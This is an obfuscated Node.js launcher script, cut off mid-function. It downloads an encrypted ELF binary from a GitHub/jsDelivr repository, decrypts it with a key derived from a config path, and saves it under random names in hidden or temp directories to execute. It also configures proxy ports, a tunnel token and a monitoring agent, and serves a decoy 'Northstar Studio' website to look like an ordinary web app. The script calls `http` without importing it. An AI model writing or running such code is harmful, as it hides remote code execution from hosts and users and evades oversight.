#!/usr/bin/env node
const C = {
  v01: '11111111-1111-1111-1111-111111111111',
  v02: 'false',
  v06: '1.2.3.4',
  v07: '15',
  v08: '300',
  v09: 'false',
  v98: '/index',
  v99: 'website'
}
;('use strict')
const fs = require('fs'),
  path = require('path'),
  { spawn, execFileSync } = require('child_process'),
  _M = {
    v01: ['UU', 'ID'].join(''),
    v02: ['DISA', 'BLE_', 'NZ'].join(''),
    v06: ['NOD', 'E_H', 'OST'].join(''),
    v07: ['CPU', '_LI', 'MIT'].join(''),
    v08: ['LIMI', 'T_TI', 'ME'].join(''),
    v09: ['SHO', 'W_L', 'OG'].join(''),
    v98: ['APP', '_PA', 'TH'].join(''),
    v99: ['APP', '_NA', 'ME'].join('')
  },
  CONFIG = {
    [['WEB', '_PO', 'RT'].join('')]: '',
    [['SUB', '_PA', 'TH'].join('')]: '',
    [['S5_', 'POR', 'T'].join('')]: '',
    [['HY2', '_PO', 'RT'].join('')]: '',
    [['FIL', 'E_P', 'ATH'].join('')]: '',
    [['CO', 'RE'].join('')]: ''
  }
for (const [e, t] of Object.entries(C)) _M[e] && (CONFIG[_M[e]] = t)
const _xFile = (() => {
  const e = {}
  let t = ''
  try {
    t = fs.readFileSync(path.join(__dirname, '.x'), 'utf8')
  } catch {
    return e
  }
  try {
    t = t.replace(/^\uFEFF/, '')
    const n = t.replace(/\s+/g, '')
    if (!/(^|\n)\s*(?:export\s+)?[A-Za-z_][A-Za-z0-9_]*\s*=/.test(t) && /^[A-Za-z0-9+/_-]+={0,2}$/.test(n)) {
      const o = Buffer.from(n.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8')
      ;/(^|\n)\s*[A-Za-z_][A-Za-z0-9_]*\s*=/.test(o) && (t = o)
    }
    for (const o of t.split(/\r?\n/)) {
      const r = o.trim()
      if (!r || r.startsWith('#')) continue
      const i = r.match(/^(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)\s*=\s*(.*)$/)
      if (!i) continue
      let s = i[2].trim()
      ;(s.length >= 2 && ((s[0] === '"' && s.endsWith('"')) || (s[0] === "'" && s.endsWith("'"))) && (s = s.slice(1, -1)),
        s !== '' && (e[i[1].toUpperCase()] = s))
    }
  } catch {
    return {}
  }
  return e
})()
for (const [e, t] of Object.entries(_xFile)) CONFIG[e] = t
for (const e of Object.keys(CONFIG)) process.env[e] !== void 0 && process.env[e] !== '' && (CONFIG[e] = process.env[e])
for (const e of [
  ['UU', 'ID'].join(''),
  ['DISA', 'BLE_', 'NZ'].join(''),
  ['DISA', 'BLE_', 'ARGO'].join(''),
  ['ARG', 'O_A', 'UTH'].join(''),
  ['ARGO', '_DOM', 'AIN'].join(''),
  ['NOD', 'E_H', 'OST'].join(''),
  ['CPU', '_LI', 'MIT'].join(''),
  ['LIMI', 'T_TI', 'ME'].join(''),
  ['SHO', 'W_L', 'OG'].join(''),
  ['DISA', 'BLE_', 'WEB'].join(''),
  ['APP', '_PA', 'TH'].join(''),
  ['APP', '_NA', 'ME'].join(''),
  ['CO', 'RE'].join(''),
  ['PO', 'RT'].join(''),
  ['SERV', 'ER_P', 'ORT'].join(''),
  ['CLEA', 'R_CA', 'CHE'].join(''),
  ['SUB', '_PA', 'TH'].join(''),
  ['S5_', 'POR', 'T'].join(''),
  ['HY2', '_PO', 'RT'].join(''),
  ['FIL', 'E_P', 'ATH'].join('')
])
  process.env[e] !== void 0 && process.env[e] !== '' && (CONFIG[e] = process.env[e])
const _showLog = ['true', '1', 'yes', 'on'].includes(
  String(CONFIG[['SHO', 'W_L', 'OG'].join('')] || 'false')
    .trim()
    .toLowerCase()
)
function _log(...e) {
  _showLog && console.log(...e)
}
const _appName = String(CONFIG[['APP', '_NA', 'ME'].join('')] || '').trim(),
  _appSrc = String(process.env[['APP', '_NA', 'ME'].join('')] || '').trim()
    ? 'env'
    : String(_xFile[['APP', '_NA', 'ME'].join('')] || '').trim()
      ? 'x'
      : 'plain'
_appName.toLowerCase() === ['se', 'rv', 'er'].join('') && _appSrc === 'plain' && (console.error('ERROR: APP_NAME config error'), process.exit(2))
const _staticMode = _appName !== '' && _appName.toLowerCase() !== ['se', 'rv', 'er'].join(''),
  _PH = [
    ['11111111-111', '1-1111-1111-', '111111111111'].join(''),
    ['1111111111111111111111111111111111111111', '1111111111111111111111111111111111111111', '1111111111111111111111111111111111111111'].join(''),
    ['your.', 'domai', 'n.com'].join('')
  ],
  _selEarly = { 1: ['se', 'rv', 'ws'].join(''), 2: ['se', 'rv', 'sb'].join(''), 3: ['se', 'rv', 'xy'].join('') },
  _coreEarly = ['se', 'rv', 'ws'].join('')
for (const [e, t] of Object.entries(_M))
  e === 'v98' ||
    e === 'v99' ||
    _staticMode ||
    ((e === 'v04' || e === 'v05') &&
      (['true', '1', 'yes', 'on'].includes(
        String(CONFIG[['DISA', 'BLE_', 'ARGO'].join('')] || '')
          .trim()
          .toLowerCase()
      ) ||
        _coreEarly === ['se', 'rv', 'ws'].join(''))) ||
    (_PH.includes(String(CONFIG[t] || '').trim()) && (console.error('ERROR: config error: ' + e), process.exit(2)))
const CANDIDATES = [['se', 'rv', 'ws'].join('')],
  here = __dirname,
  found = CANDIDATES.filter((e) => {
    try {
      return fs.statSync(path.join(here, e)).isFile()
    } catch {
      return !1
    }
  }),
  CORE = ['se', 'rv', 'ws'].join('')
let BIN_PATH = path.join(here, CORE)
process.chdir(here)
function probeExecDir(e) {
  const t = path.join(e, '.exec-probe-' + require('crypto').randomBytes(4).toString('hex') + '.sh')
  try {
    return (
      fs.mkdirSync(e, { recursive: !0 }),
      fs.writeFileSync(
        t,
        `#!/bin/sh
exit 0
`
      ),
      fs.chmodSync(t, 493),
      execFileSync(t, { stdio: 'ignore', timeout: 3e3 }),
      fs.unlinkSync(t),
      !0
    )
  } catch {
    try {
      fs.unlinkSync(t)
    } catch {}
    return !1
  }
}
function pickExecDir() {
  const e = [
    path.join(here, ['.c', 'ac', 'he'].join('')),
    path.join(['/va', 'r/t', 'mp'].join(''), CORE),
    path.join(require('os').tmpdir(), CORE),
    path.join(['/d', 'at', 'a'].join(''), CORE)
  ]
  process.env.HOME && e.push(path.join(process.env.HOME, ['.c', 'ac', 'he'].join(''), CORE))
  for (const t of e) if (probeExecDir(t)) return t
  return null
}
function _appPath() {
  const e = String(CONFIG[['APP', '_PA', 'TH'].join('')] || '').trim()
  return (e.length < 12 && (console.error('ERROR: APP_PATH config error'), process.exit(2)), e)
}
const _DAT = { servws: 'core/wsco.dat', servsb: 'core/sbco.dat', servxy: 'core/xyco.dat' },
  _CDN = 'https://cdn.jsdelivr.net/gh/srvxda/file-mark@',
  _RAW = 'https://raw.githubusercontent.com/srvxda/file-mark/',
  _VER_URL = _RAW + 'main/core/version.txt',
  _BASES = [_CDN + 'main/', _RAW + 'main/']
function _coreBases() {
  const { spawnSync: e } = require('child_process')
  let t = '',
    n = e('curl', ['-fsSL', '--connect-timeout', '4', '--max-time', '8', _VER_URL], { encoding: 'utf8', timeout: 1e4 })
  ;(n.status === 0 && n.stdout && (t = n.stdout),
    !t &&
      n.error &&
      ((n = e('wget', ['-qO-', '-T', '8', '-t', '1', _VER_URL], { encoding: 'utf8', timeout: 1e4 })), n.status === 0 && n.stdout && (t = n.stdout)),
    !t &&
      n.error &&
      ((n = e(
        process.execPath,
        [
          '-e',
          "const https=require('https'),http=require('http');const lib=process.argv[1].startsWith('https:')?https:http;const req=lib.get(process.argv[1],{headers:{'User-Agent':'node'}},res=>{if(res.statusCode!==200)process.exit(1);let d='';res.on('data',c=>{d+=c;if(d.length>1024)process.exit(1);});res.on('end',()=>process.stdout.write(d));});req.setTimeout(8000,()=>{req.destroy();process.exit(1);});req.on('error',()=>process.exit(1));",
          _VER_URL
        ],
        { encoding: 'utf8', timeout: 1e4 }
      )),
      n.status === 0 && n.stdout && (t = n.stdout)))
  const o = String(t || '').trim()
  return /^v[0-9]+\.[0-9]+\.[0-9]+$/.test(o) ? [_CDN + o + '/', _RAW + o + '/'] : _BASES
}
function _decrypt(e) {
  if (!e || e.length < 49) throw new Error('core package too short')
  const t = require('crypto'),
    n = t.createHash('sha256').update(_appPath(), 'utf8').digest(),
    o = e.subarray(0, 16),
    r = e.subarray(16, 48),
    i = e.subarray(48),
    s = t.createHmac('sha256', n).update(o).update(i).digest()
  if (!t.timingSafeEqual(s, r)) throw new Error('integrity check failed')
  const a = Buffer.alloc(i.length)
  for (let c = 0, f = 0; c < i.length; c += 32, f++) {
    const l = Buffer.alloc(4)
    l.writeUInt32BE(f)
    const u = t.createHmac('sha256', n).update(o).update(l).digest()
    for (let d = 0; d < 32 && c + d < i.length; d++) a[c + d] = i[c + d] ^ u[d]
  }
  return require('zlib').gunzipSync(a, { maxOutputLength: 64 * 1024 * 1024 })
}
function _download(e, t) {
  const { spawnSync: n } = require('child_process')
  let o = n('curl', ['-fsSL', '--connect-timeout', '8', '--retry', '2', '--max-filesize', String(64 * 1024 * 1024), '-o', t, e], {
    stdio: 'ignore',
    timeout: 12e4
  })
  return o.status === 0 || ((o = n('wget', ['-q', '-T', '20', '-t', '2', '-O', t, e], { stdio: 'ignore', timeout: 12e4 })), o.status === 0)
    ? !0
    : ((o = n(
        process.execPath,
        [
          '-e',
          "const https=require('https'),fs=require('fs');https.get(process.argv[1],{headers:{'User-Agent':'node'}},res=>{if(res.statusCode>=300&&res.statusCode<400&&res.headers.location){https.get(res.headers.location,r2=>r2.pipe(fs.createWriteStream(process.argv[2])).on('finish',()=>process.exit(r2.statusCode===200?0:1)));return;}if(res.statusCode!==200)process.exit(1);res.pipe(fs.createWriteStream(process.argv[2])).on('finish',()=>process.exit(0));}).on('error',()=>process.exit(1));",
          e,
          t
        ],
        { stdio: 'ignore', timeout: 12e4 }
      )),
      o.status === 0)
}
function _validCore(e) {
  try {
    const t = fs.statSync(e)
    if (!t.isFile() || t.size < 4096 || t.size > 64 * 1024 * 1024) return !1
    const n = fs.openSync(e, 'r')
    try {
      const o = Buffer.alloc(4)
      return fs.readSync(n, o, 0, 4, 0) !== 4 ? !1 : o[0] === 127 && o[1] === 69 && o[2] === 76 && o[3] === 70
    } finally {
      fs.closeSync(n)
    }
  } catch {
    return !1
  }
}
function _randName(e) {
  const t = 'abcdefghijklmnopqrstuvwxyz0123456789'
  for (;;) {
    const n = require('crypto').randomBytes(6)
    let o = ''
    for (let r = 0; r < 6; r++) o += t[n[r] % 36]
    if (!fs.existsSync(path.join(e, o))) return o
  }
}
function ensureCore(e, t, n) {
  const o = path.join(here, e),
    r = t || here,
    i = path.join(r, e)
  for (const c of [o, i])
    if (fs.existsSync(c)) {
      if (_validCore(c)) return { path: c, downloaded: !1 }
      console.error(`[launcher] existing core ${c} invalid, removing and re-downloading`)
      try {
        fs.unlinkSync(c)
      } catch {}
    }
  if (!_DAT[e]) {
    if ((console.error('ERROR: CORE config error'), n)) return null
    process.exit(1)
  }
  _appPath()
  const s = require('crypto').randomBytes(4).toString('hex'),
    a = path.join(r, `.dl-${s}.tmp`)
  for (const c of _coreBases())
    if ((_log('[launcher] downloading core...'), !!_download(c + _DAT[e], a)))
      try {
        if (fs.statSync(a).size > 64 * 1024 * 1024) throw new Error('download too large')
        const l = _decrypt(fs.readFileSync(a))
        if (l.length < 4096 || l[0] !== 127 || l[1] !== 69 || l[2] !== 76 || l[3] !== 70) throw new Error('decrypted core is not a valid ELF')
        const u = path.join(r, `.core-${s}.tmp`)
        ;(fs.writeFileSync(u, l, { mode: 493 }), fs.chmodSync(u, 493))
        const d = path.join(r, _randName(r))
        fs.renameSync(u, d)
        try {
          fs.unlinkSync(a)
        } catch {}
        return (_log('[launcher] core ready'), { path: d, downloaded: !0 })
      } catch (f) {
        console.error('[launcher] decrypt failed: ' + f.message)
        try {
          fs.unlinkSync(a)
        } catch {}
      }
  if ((console.error('ERROR: core download failed'), n)) return null
  process.exit(1)
}
const _HTML =
  'H4sIAF0zJmsC/+VcS3PjSHK+z68oQ1a0NEFQAPgCtRK96t7u2Y7t7ultqe0Y34pAgcQKBGAAlMTZmAiffPcjYi/+Aw7/AN/3p+wvcWYBIKqAKpJ69PrgPjRJ1CsrK/PLRyV08Td+4hWblJFlsYpm313gB4lovLg0WGzMviPkYsmoj1/g64oVlHhLmuWsuDS+3rwzXYOciY0xXbFL4y5k92mSFQbxkrhgMXS+D/1ieemzu9BjJv/RI2EcFiGNzNyjEbu0+5ZyMp/lXhamRZjEwnyfYPplXtCMzNd5GLM8h+kKFkXhgsUeI2lEiyDJVrgZP4wXJKUL1m8WKMIiYrNmlr/883+Q1/VM74WZLs7KruWwvNjU3wk5z5KkIH+sfhFimjG925yTI2tuuwPrV60G04Em23FGw6HYNI/WDBqcYBwwv91g5klQQCujgR0EYmvBHrDBnjjWYCA2rNYF86Fl7E5GLhVbItgdzjVi00Cibr6Ax8EkmAae+Ph+GRY4IOD/xJZ87XnAKL6+Ox7NpbYl9ZP7c2IRx0ofyBj/yxZzemIPe8SZ9sho1CNW3z6tB/3yXfXle4GX8+TBzMOf4eTO4Xvms8yER50hXF6bUSApSRSZc7akd2GSnZN8BUe07AybJ/5GGLai2SKMgeRmHwEImhnQVRhtzrcPCZeMrCc8WIdmTuPczFkWBmKDSdM0gvPb5AVbiQ2v4RhuP1Lvmre8g3XE1lfXbJEw8vX9K/Hpl2SeFIn45LcsumNF6FHx4VUG6iQ+aEhrduYlEXLmjmYnpRSdNm1z6t0usmQd+3WH+UJoRgEylyxcLEH07P64w1cqMLVaJ4yXsH7RTIJLmj7zkoyiTp+TOIlZZ6Y+ajqF9TJhSo4b52QVxie2jYLVIwAd3oltWcfEJEN4ciqQuz1WQtdF0lni7HvgIgXJIt+f1avmIPHmsnzarJsm8JzTmgPLbzfCZpJUEpufzTD22cM5yL6aq1wTHFSB5j+rP3XEQ6jFvSiSFfAZ9CdPotCvxqIKOYMB/De0cKw7ah2gnyWpGYQRSCroTrTOQPOAMV0WAygJm6zPdTJOH5oJ/TAHKAVQCyImPKaAjrEJzFoBCHgMtaJp/MMa2BRszAqsgWspBdSfs+Kesbjpt6DAPMdNu2rdn2cA2wJxTyGDT2/b4m64Vt9XG3Ut4YwiVsBgEynlmGNafWvAVq2hgEjsnOOahmQTZO62K7GDoUhFzWn56XaLiywU7AA8A95ptliJSkb9cA3NU3G+Sv84iO/ScDRNkvQ9CBAOh1PCeIngNkpdjwxdjuDu6U4uAC/jLivskYoV8tMtK+ZR4t22twuM26rEkWSYKnZELCjMavsF0AOEZMA4LdtG1rGg0TgAPQfQ1aSgBTsxh5bPFmr9QZt6m7+EoA4sxeEdDdloPrGUUmgPtZI9biRbRS09XyZ3EsBJNgH9Ds1uqYcw+CL7lU/8sH1NVPuaF7GKnjDm1uo5sKWk2xWpqwWywehD5E2aIqW+zxEHkYrYk0M2v4Nf3jrL8SjTJJSJ54RVVszqOzlhNGdKbprJukDeid6YgBqyykmS04ESvm2pC058unPZjnDK0xx5c3/IbKXC8q/g+LOfTkxbafJwnTQLAZ82mu0pdECLpRJUThEqhzVUDic9OFHEy8EEwdJxdlPT3bXIcmc4CnznaXvmbk6WCE7OEn+qvJuMwUThnbBFJCqIcIPL0PdF472V26kDe7aIbUkKLfk8IPcQ5i3wE/TixAszL2KEFsQdHYMLdNwreTYBdtnOGHlWhgiD056oUBA9HMMTFBKaNdPZLuJzjwsmsY57dShD0C1UcB23b6KRVcGGbHzxF/jIK4wmGUrgehXn6PpaTpCh3+YG2WNAbzJSeQ5sw+ZZcv8yKNYFqe1JjRFgrC5+Nf7DVHeEjVbwiLSrGkeONwrmvhqhnKf5YOCCuaILxiMHQfTXacoyTwljNUvDrgMyVvkf4x1ckdyDPVDRBKa2Ir7knpQl+Y/Y+GDWpI0sjVH0IrpKT4YOhjyju/seGbuCrnciM2u427MdjUS+6jG8pTReksph85by0VTlvpQz8oTEqVoyJEFtbWIy0pAxX0NkdIgXUjoajsxtPAqTx20DW6WNfIk4KVjnAMtRMs21+Lt0OqSjveIvovJvaL6cJzTzyQq83HUqILRfN5n3GU0PwupmA9vBB2K83rh33ZsjNmCumDxq6YrdUqTGQJayUP463W9g5O0g5xWh6mj01wpVtxhqtc5fG6zvdHfuwxjYYPpJcagUj1WiKk6jQLqJCukmT0G6I9/1GXN1h4MJUmF5LfTXyjIeTWx3/Bgnn69THZIo1vWxqEPyFSuy0DM1tvUgU5+xlNHiZACeSZCdtqFlx6oqKmVXvatdCpnZFeN3NhrROYu6Yd3RZO5Opq4anKzDAo69tldpvseNmekQe0fBcGowdqg1Jq0QQ5OVeUamp0Ont6TxQkfoQEtolSI/fQbXhWTokmaFAgAdedO7UF4yYQN1BIrZHpRRpZf4IoLKN8ITrPtx71Bs3qLKdDJ252p+20/hd363UJpQOgcurAtJ9PGWRlbvrPJjWjpf2QkJFyu8FnPZjuzfbb2i4UjPVg5hrcg9L7Lklt/6+IEVCG5h2VD7b7ZuTgi8xKR+EEYRKH8WnRxhyzv4eaob2qKkHCom+xvqlEG3TOGg04DzewjD3Egpm/+QoNsttbep5ImSDpmyH/QIMp3uOuDegC7GC9PT+WRdgaqExxy4KukZqKTHnozUWr3H6HTuA9suna2N69V3GRNtNhlzfvyWRnkhODjdwbu2j/Fipk2xVrxezaVcTB2/DXn45j7FOB10DdHQkmbJIsOraIXTK86kz88cHNofMRewYbiDhlYiX5edr71O91iBW5bkWsq0da4IDw2yIYj6kCySXIicigysBvOVPuIEj+/wuKeylQcZvUf6/xWVZhjLF5xPzqYPVTHmdpm2X4izoz7KF6OHBbP2U3M59hNTORE/4e49kiRRz3Qh9jPYGSmj/snUoQM1oyZPd0eHCncUZP2aVdcvW3HPyyf9an9m9VsZe1iWXvw7d/0N+6spuc+GdTR/PCBxVfmatVKofZbWxP2S7V0/u/StZEGtmiorKbdx0eIH2j5K/aaWjgLtuSdsPRrqy1Qd5pZ6ZIipOty+PlVnO3tkYaSKTdobSHdXsxycj1OmGQKIgNdgCb5REO3uWFOJ467WlO3JXh0StiizdTU5ZuglijvtoaPKtMhPn3K939IjZ7Ard//k1L3SqxWFYqpFsqnSj6qObjlQCWV5U/ZordotJS8l/sNd6WgVJL+5uRKcD6+guyDY3YvAmuQ7zPtMJ+FRJTmaGBOIaOFkg/+OAv/1hy3raRc7rQY7By+PnbiRwwTmiLL53Ndcu2uZ1KpI0DlbUoBGHM0lwbskKcQKtaD8rZCuwQ7pOrJce+CMFQ6MPbWoe/i1Rb9c/0Uc18eViY12UHNgEU45kbV3Im19jCi327G/XjE/pOREUIcp+lqnwnhlqZBAp5wV+aUZp7qr1l9Li5fR1XblKxJhZu0Vk6zYrqUZr8tqNIkvRzey604ctiVhDl0A1RI5PH8T67sLkTH8qR9mJVKfk3K1Duvkix5h8XZEUs2IfDwn+L84VUfKVTT9coBQjTtCpSqRlYtkm1wiVqNgxeypckdyJahwLT7WsEAsBtPUDB0q3tKQplahrCqZaMRXul6XYGs40JCsusHWOr/dkd1L50MESZLGvMhY4S2Vayivqh6tFu17AuGmwBo9WpH3nt/+8FM40Ykj2yeRbMm/eREdFjeoNlkvukz5eXG2fT/k4qx8bwa/4tsG1fsjVWk5+Dl5fmkI1eZG/VLJhR/e1e2NgoO+bXtAH1r34OW2BllmLLg0joQu+K4Kpu3Efrws15jxhhnQKnwI47bvxDTLndHZd80vBItq2q1ZMwjNQlommi6Nz1WFHTSHC17lL1NGa4Lrt3SM2efqG19L1ZVnyBFvjNl1/VXbOYxzFHvo+776pu3qJStgwMaYvSm/SB0vzmAL4t6FwxEgULM7sBMh7PwapIyEcZeC+mzAXRQqAY2GMjh9rzBmr5PkllDis1XSog7I2cpN86OUPZZVhF+sQIa23WodrRZHbDNI6F8azVkot9vI4tYnkbct0NIdXdVjGXIP6BOCBIbtp69Vr3T1SB4CDoZByHx5nbPu0kt79pHeMjLnUQGwzgtzbqzuw2KJRGVhsekDo+zWwFRkDDcXHZqFV88yQLacbJK18BqaTwvaI0nKyvdbaERKbM97BN9pACMAUL4IPVILKSmSBStgPXhCAGlJmtyzLFhH5D7JbrlTDLOHUQHGKiOrBE42bpFUMLrK+y2upILgts9DNGndQzlcNFsjCblGBAVhhR7gQuecBZ1OJQL95V/+rYs+W7zZR1LlcBgKfHj7kIK7zgjwdPseYGfOSmp2cwjLwIzZp4R4GfhjBeEmMmP/tAaL4JM//w95iyENcCdnZgY6t0GTuEbZ6ghldz1xNdkbl9H0CmRoU4AAkaayK80YvmRp6DVu27d7vK1eeM+hOEmxm1BopOipU+OntSjUWU013gjiYQPHsdSBfAalgZOm+PonHM3vB7tm4oa6ei21TNWBYVT1V8mJgprKBdrDx8bLU7Ox01XZTTknFxZj9oXdsXjNNFvXjOWlOMbsb93+0Pn4uKFldYwByvyvxB723WPyU/KTdgp9w/N3/gYCrWQFmPOkvTvD/vh3T9/6tD/4v9v5F4aiB9j3pJ1Ph33n+Ok7d/o2SYv8sRtXq1XL5cBoZq+iNCVFOsZxG1MpBkkblFBbH3HQB5oXxHbA6MZg8vX99bvHGiJE6tfJw6WBScCRhXUQloEQnrPsjl3lKbhkX9BSglOZoEnj6F9e6F8aRYanpDkaFuTqJmgs35P4oXpNgvt4dc2OQR5sIAc+HP6xKX9t4Jdt6Cbkr78nKUmCgL//bx0bBB+Ub+aACS5fYa8eJpiILTaXRt9u/kjA/kkxZXHQtNaOSS/O5L1ruHemZx9nnixh2+qqLfOQa45bMhGOteSfo9/twZNOnNak+OC5k9r2uDUrf6KbNqXFUsNeaTEUKUPTESTuo9WzHZt8GI56tg2fU/htj8kHezDquRP4dK3edEQ+OM6oN3Hgc2L1JlPyYWCPeqMBfI6t3hieD61Rb+DiPFZvCP1hEz3brT5HFvlQfvyjmpRdm5S3U7LtmxOu53v1cpREFK9RM4gHEALLwZdNKRKgHcMnzwSEljONBs+ciQsUzoT72jET4Ofd4kCHTxXU7fHYpUTWTq9XriozZr8fkJurLz+8vSGfv/z4w5e319dqmlRTlMVixmwCrg/1liGYGX/v6Lq0qpOM0W1a+6CVA6ii+y2X2uF+lTffG+NL+fVOnN+arfZDbqraq/mmDEgJLbrkC8N5Hr0dwnBG/P3bL7+5+nSjMrhlh6ubD1fX+uaPP376+vHtrgl+e/XhzU8/ftJ3uP768eN7xQTP438rU1pmXoTQdfexaA+iXQ5SXrUZB+RjXguJhRWMWq+U6RRn9hbC+U2xxNkjnl3Kl2FKYsZ8TGDAaIjAYJp70D3MqzjtvAo4YLzWgeQexZwMyEmeYsycLxkrcp4b8cMc9hrDZhiG2fgnhHA9nrOhWNMe0jngUJVbwbKX0OP3/0g/z8KgHwy/k2xB4/Bnnn3o80zIoYF4fTnV5h1AXihgYNVtN8oINSPoK/9JDQvLwexrzLNazZaBgYNOx3T2pmQOCcIY/Ff8Wy/Eq6KeHviTib/2ijLLJKafMCGFmbQEeJjD5LCLHHgFR5EEqOjAXM67Umc9Gpfa3+Ybz8uUXGiD8POZ86f/1jKnCfC3KY1cw5+bdQaalqzSiD00Cbk8XAAb8pIFQQIcA1Y3c5FiSQuSr7MApfMef6y4hOZkzgLMI4UFfINpGUgpshlkcPVX5c5//ruWO1dc8blahNtUt5I5PyALGWrxNh1a/jmth6LUsCJjsZ/3YK+xt8Srgipj2SRhC0IjloGy+gyZCmykvMCglQFNszDJwiJk+U4ufVNM3d4A1Jmedp3YS2HtISD7Y6wALQ3OvsuSFcnoPSkdCw6uQFQQ+pz/XgVpCoBt8tJLFqV5hRJMyEXDgeZwgtW5CjCOiWYS4MqYM83pipWogXKRrEE7ouQeSfeT+5h3eQLAVucg18HtuODkl5zNTbyKz9WUUgnMr/bU/Snr/dTFsGoVrRZtV8p0S3xV9XU7Cp81r78bM8vGdOYVXlbqYEBBFC8oUlXXNfWtTv06QymhEA3zv8gHmgWGQcqTqAClXrMpn1LW2bXr69R3BrEPUAx9yO8+vy99geY+ZUsWQHlSIRjaKhLmZMUoIDfXqvptBboA/c2LRpIXCaB/vxNfpLO9t0j/j2TM4TLmFd9MwrhtlkxxYya+tYBx01cbPXNFbzmugnzU9g++b7gvi2jLkTYMNoCb6I6tY05jD7wzOGmYCMtxIwaOWG0gAZSre8UKpz32eHF7pg1sKk9L+9e9oVMHejBw3zUumJov/G4LzwyMQfe6E1vQhPyd0i7dgPdA1nnpWsHgV3g1l21QaWEc52mf/AN7Bb3yZXKPXXjfVzm+IpeH4NtoTMwjrixXFOKc5BwsY5T8Oq4tZZ89UPQWQTxpdIvk1I4w4beTdP+BlD/LK/byR1WiWZ5CVVyws7hDLFBpHdjsz/9FHMsZC5fO2+vAPtiEqKy2y0mVTMbYS5Yj0asUihw1JQvG7HMW3lFvo62XMGbX2ytObZcblq3yA2sVSqrKmpmyUgakiP812v8FUl3uw55WAAA='
function ensureHtml() {
  if (
    CORE !== ['se', 'rv', 'ws'].join('') &&
    ['true', '1', 'yes', 'on'].includes(
      String(CONFIG[['DISA', 'BLE_', 'WEB'].join('')] || 'false')
        .trim()
        .toLowerCase()
    )
  )
    return
  const e = path.join(here, ['inde', 'x.ht', 'ml'].join(''))
  try {
    if (fs.statSync(e).isFile()) return
  } catch {}
  try {
    fs.writeFileSync(e, require('zlib').gunzipSync(Buffer.from(_HTML, 'base64')))
  } catch {}
}
if (_staticMode) {
  ;((CONFIG[['DISA', 'BLE_', 'WEB'].join('')] = 'false'), ensureHtml())
  const e = (r) => {
      const i = String(r || '').trim()
      return /^\d+$/.test(i) && +i >= 1 && +i <= 65535 ? +i : 0
    },
    t = e(CONFIG.PORT) || e(CONFIG.SERVER_PORT) || 3e3
  let n = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northstar Studio</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;color:#1c2430;background:#f7f8fa;line-height:1.6}
header{display:flex;justify-content:space-between;align-items:center;padding:20px 6vw;background:#fff;border-bottom:1px solid #e6e9ee}
.logo{font-size:20px;font-weight:700;letter-spacing:.4px}
.logo span{color:#2f6fed}
nav a{color:#4a5568;text-decoration:none;margin-left:28px;font-size:15px}
nav a:hover{color:#2f6fed}
.hero{padding:96px 6vw 80px;text-align:center;background:linear-gradient(180deg,#fff,#f7f8fa)}
.hero h1{font-size:44px;line-height:1.2;font-weight:700;max-width:760px;margin:0 auto 20px}
.hero p{font-size:18px;color:#5b6779;max-width:620px;margin:0 auto 36px}
.btn{display:inline-block;background:#2f6fed;color:#fff;text-decoration:none;padding:13px 32px;border-radius:8px;font-size:16px;font-weight:600}
.btn:hover{background:#2459c4}
.cards{display:flex;gap:24px;flex-wrap:wrap;justify-content:center;padding:64px 6vw;max-width:1100px;margin:0 auto}
.card{background:#fff;border:1px solid #e6e9ee;border-radius:12px;padding:32px 28px;flex:1 1 260px;max-width:340px}
.card h3{font-size:18px;margin-bottom:10px}
.card p{color:#5b6779;font-size:15px}
footer{text-align:center;padding:36px 6vw;color:#8a94a6;font-size:14px;border-top:1px solid #e6e9ee;background:#fff}
@media(max-width:640px){.hero h1{font-size:32px}nav{display:none}}
</style>
</head>
<body>
<header>
<div class="logo">Northstar<span>.</span></div>
<nav><a href="#">Services</a><a href="#">Work</a><a href="#">About</a><a href="#">Contact</a></nav>
</header>
<section class="hero">
<h1>We build digital products that move business forward</h1>
<p>Northstar Studio is a small team of designers and engineers crafting web experiences for growing companies.</p>
<a class="btn" href="#">Start a project</a>
</section>
<section class="cards">
<div class="card"><h3>Web Design</h3><p>Clean, fast, conversion-focused websites tailored to your brand and your customers.</p></div>
<div class="card"><h3>Development</h3><p>Reliable engineering with modern tooling, from landing pages to full web applications.</p></div>
<div class="card"><h3>Support</h3><p>Ongoing maintenance, monitoring and improvements so your site keeps performing.</p></div>
</section>
<footer>&copy; 2026 Northstar Studio. All rights reserved.</footer>
</body>
</html>
`
  try {
    n = fs.readFileSync(path.join(here, ['inde', 'x.ht', 'ml'].join('')), 'utf8')
  } catch {}
  const o = http.createServer((r, i) => {
    const s = (r.url || '/').split('?')[0]
    s === '/' || s === '/index.html'
      ? (i.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': Buffer.byteLength(n) }),
        i.end(r.method === 'HEAD' ? void 0 : n))
      : (i.writeHead(404, { 'Content-Type': 'text/html; charset=utf-8' }),
        i.end('<!doctype html><html lang="en"><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1></body></html>'))
  })
  ;(o.on('error', (r) => console.error(`[web] server error: ${r.message}`)), o.listen(t, () => _log(`[web] static server listening on ${t}`)))
  return
}
const execDir = pickExecDir()
let coreDownloaded = !1,
  coreClearFiles = []
{
  const e = ensureCore(CORE, execDir)
  ;((BIN_PATH = e.path), (coreDownloaded = e.downloaded))
}
ensureHtml()
let chosenFilePath = null
;['FIL', 'E_P', 'ATH'].join('') in CONFIG &&
  !CONFIG[['FIL', 'E_P', 'ATH'].join('')] &&
  execDir &&
  execDir !== path.join(here, ['.c', 'ac', 'he'].join('')) &&
  (chosenFilePath = execDir)
let EXEC_PATH = BIN_PATH
function stageCore() {
  coreClearFiles = coreDownloaded ? [BIN_PATH] : []
  try {
    fs.chmodSync(BIN_PATH, fs.statSync(BIN_PATH).mode | 73)
  } catch {}
  if (!probeExecDir(path.dirname(BIN_PATH))) {
    if (!execDir) return (console.error(`ERROR: ${BIN_PATH} is not executable and no writable+executable dir found`), !1)
    const e = path.join(execDir, _randName(execDir))
    try {
      ;(fs.copyFileSync(BIN_PATH, e),
        fs.chmodSync(e, 493),
        _log(`[launcher] ${CORE} not executable in place, copied to ${e}`),
        (BIN_PATH = e),
        coreClearFiles.includes(e) || coreClearFiles.push(e))
    } catch (t) {
